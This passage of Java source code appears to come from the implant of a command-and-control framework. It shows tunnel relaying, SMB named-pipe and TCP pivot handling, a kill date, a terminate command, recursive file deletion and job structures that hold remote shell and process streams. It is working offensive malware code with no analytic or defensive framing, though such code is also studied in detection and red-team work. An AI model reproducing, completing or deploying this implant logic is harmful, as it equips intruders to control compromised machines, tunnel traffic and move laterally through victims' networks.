				byte[] buffer = new byte[Math.min(tunnel.sock.getInputStream().available(), 0x10000)];
				int read = tunnel.sock.getInputStream().read(buffer);
				if (read <= 0) {
					tunnel.state = TUNNEL_STATE_CLOSE;
					packStatus(tunnel.id, COMMAND_TUNNEL_START_TCP, tunnel.type, TUNNEL_CREATE_ERROR);
					break;
				}
				out.put32(tunnel.id);
				out.put32(COMMAND_TUNNEL_WRITE_TCP);
				out.putBytes(Transport.slice(buffer, 0, read));
			}
		}
		catch (IOException e) {
			tunnel.state = TUNNEL_STATE_CLOSE;
			packStatus(tunnel.id, COMMAND_TUNNEL_START_TCP, tunnel.type, TUNNEL_CREATE_ERROR);
		}
	}

	private void readUdpTunnel(Tunnel tunnel) {
		try {
			byte[] buffer = new byte[0xFFFFC > 65507 ? 65507 : 0xFFFFC];
			DatagramPacket packet = new DatagramPacket(buffer, buffer.length);
			tunnel.udp.setSoTimeout(1);
			tunnel.udp.receive(packet);
			out.put32(tunnel.id);
			out.put32(COMMAND_TUNNEL_WRITE_TCP);
			out.putBytes(Transport.slice(buffer, 0, packet.getLength()));
		}
		catch (Exception ignored) {
		}
	}

	private void processPivots() {
		for (int i = 0; i < this.pivots.size(); i++) {
			Pivot pivot = this.pivots.get(i);
			byte[] frame = pivot.read();

			if (frame != null) {
				out.put32(0);
				out.put32(COMMAND_PIVOT_EXEC);
				out.put32(pivot.id);
				out.putBytes(frame);
				continue;
			}

			// nothing armed yet -> keep the pivot, only a broken channel unlinks it
			if (!pivot.eof) continue;

			pivot.close();
			this.pivots.remove(i);
			i--;

			out.put32(0);
			out.put32(COMMAND_UNLINK);
			out.put32(pivot.id);
			out.put8(PIVOT_TYPE_DISCONNECT);
		}
	}

	/// exit (Commander::Exit)

	void exit() {
		out.put32(this.exitTaskId);
		out.put32(COMMAND_TERMINATE);
		out.put32(this.exitMethod);
	}

	boolean isActive() {
		if (!this.active) return false;
		if (this.killDate != 0 && System.currentTimeMillis() / 1000 >= this.killDate) return false;
		return true;
	}

	boolean hasPending() {
		return !this.downloads.isEmpty() || !this.tunnels.isEmpty() || !this.jobs.isEmpty() || !this.pivots.isEmpty();
	}

	/// helpers

	/** [COMMAND_ERROR][code] -- the taskId is already in the stream (Commander.cpp:165-167). */
	private void error(int code) {
		out.put32(COMMAND_ERROR);
		out.put32(code);
	}

	/** [taskId][COMMAND_ERROR][code] -- for commands that have not emitted the taskId yet. */
	private void errorNew(long taskId, int code) {
		out.put32(taskId);
		error(code);
	}

	private long nextId() {
		return this.rnd.nextInt() & 0xFFFFFFFFL;
	}

	private static int driveType(String root) {
		if (root.startsWith("\\\\")) return 4;                       // NETWORK
		if (root.regionMatches(true, 0, "A:", 0, 2)) return 2;       // REMOVABLE
		return 3;                                                    // FIXED
	}

	private static String absolute(String path) {
		try {
			return new File(path).getCanonicalPath();
		}
		catch (Exception e) {
			return new File(path).getAbsolutePath();
		}
	}

	private static boolean copy(File src, File dst) {
		try {
			byte[] buffer = new byte[(int) Math.max(src.length(), 1)];
			int read;
			try (java.io.FileInputStream in = new java.io.FileInputStream(src)) {
				read = in.read(buffer);
			}
			try (java.io.FileOutputStream os = new java.io.FileOutputStream(dst)) {
				os.write(buffer, 0, Math.max(read, 0));
			}
			return true;
		}
		catch (Exception e) {
			return false;
		}
	}

	private static boolean move(File src, File dst) {
		try {
			if (!copy(src, dst)) return false;
			src.delete();
			return true;
		}
		catch (Exception e) {
			return false;
		}
	}

	private static boolean writeAll(File target, byte[] data) {
		try (java.io.FileOutputStream os = new java.io.FileOutputStream(target)) {
			os.write(data);
			return true;
		}
		catch (Exception e) {
			return false;
		}
	}

	private static boolean deleteTree(File target) {
		if (target.isDirectory()) {
			File[] children = target.listFiles();
			if (children != null) {
				for (File child : children) deleteTree(child);
			}
		}
		return target.delete() || !target.exists();
	}

	private static byte[] readTcpFrame(Socket sock, Pivot p) throws IOException {
		java.io.InputStream is = sock.getInputStream();
		byte[] head = new byte[4];
		if (readStream(is, head, 4) != 4) { if (p != null) p.eof = true; return null; }
		int size = (int) Transport.le32Of(head, 0);
		if (size <= 0 || size > 0x1000000) { if (p != null) p.eof = true; return null; }

		byte[] body = new byte[size];
		if (readStream(is, body, size) != size) { if (p != null) p.eof = true; return null; }
		return body;
	}

	private static int readStream(java.io.InputStream is, byte[] buffer, int size) throws IOException {
		int total = 0;
		while (total < size) {
			int n = is.read(buffer, total, size - total);
			if (n <= 0) break;
			total += n;
		}
		return total;
	}

	/// data holders

	private static final class Download {
		long taskId;
		long fileId;
		long fileSize;
		long index;
		int state;
		String fullPath;
	}

	/** JobsController::JobData */
	static final class Job {
		long jobId;
		int jobType;
		int jobState;
		int pid;
		int lastError;
		boolean captures;
		boolean done;
		Packer records;
		ByteArrayOutputStream bytes = new ByteArrayOutputStream();
		Object handle;      // java.lang.Process of a process / shell job
		Object stdin;       // java.io.OutputStream of a shell job
		Object stdout;      // java.io.InputStream of a shell / process job
	}

	private static final class Memory {
		final int totalSize;
		final ByteArrayOutputStream buffer = new ByteArrayOutputStream();
		boolean complete;

		Memory(int totalSize) {
			this.totalSize = totalSize;
		}

		void append(byte[] chunk) {
			if (chunk == null || this.complete) return;
			this.buffer.write(chunk, 0, chunk.length);
			this.complete = this.buffer.size() >= this.totalSize;
		}

		byte[] bytes() {
			byte[] all = this.buffer.toByteArray();
			if (all.length <= this.totalSize) return all;
			return Transport.slice(all, 0, this.totalSize);
		}
	}

	private static final class Tunnel {
		long id;
		int type;
		int mode;
		int state;
		Socket sock;
		ServerSocket listener;
		DatagramSocket udp;
		InetAddress address;
		int port;

		void close() {
			try { if (this.sock != null) this.sock.close(); } catch (Exception ignored) {}
			try { if (this.listener != null) this.listener.close(); } catch (Exception ignored) {}
			if (this.udp != null) this.udp.close();
		}
	}

	private static final class Pivot {
		long id;
		int type;
		Socket sock;
		/** kernel32 pipe handle (FFM) for the SMB pivot */
		Object pipe;
		/** false = no data armed yet (keep the pivot), true = channel is broken */
		boolean eof;

		byte[] read() {
			try {
				if (this.type == PIVOT_TYPE_SMB) {
					if (this.pipe == null) { this.eof = true; return null; }
					if (Transport.pipeAvailable(this.pipe) == 0) return null;
					byte[] frame = Transport.pipeReadFrame(this.pipe);
					if (frame == null) this.eof = true;
					return frame;
				}
				if (this.type == PIVOT_TYPE_TCP && this.sock != null) {
					if (this.sock.getInputStream().available() < 4) return null;
					return readTcpFrame(this.sock, this);
				}
			}
			catch (Throwable ignored) {
				this.eof = true;
			}
			return null;
		}

		void write(byte[] data) {
			if (data == null || data.length == 0) return;
			try {
				if (this.type == PIVOT_TYPE_SMB && this.pipe != null) Transport.pipeWrite(this.pipe, data);
				else if (this.type == PIVOT_TYPE_TCP && this.sock != null) {
					this.sock.getOutputStream().write(Packer.le32(data.length));
					this.sock.getOutputStream().write(data);
					this.sock.getOutputStream().flush();
				}
			}
			catch (Throwable ignored) {
			}
		}

		void close() {
			try { if (this.sock != null) this.sock.close(); } catch (Exception ignored) {}
			Transport.pipeClose(this.pipe);
			this.pipe = null;
		}
	}
}
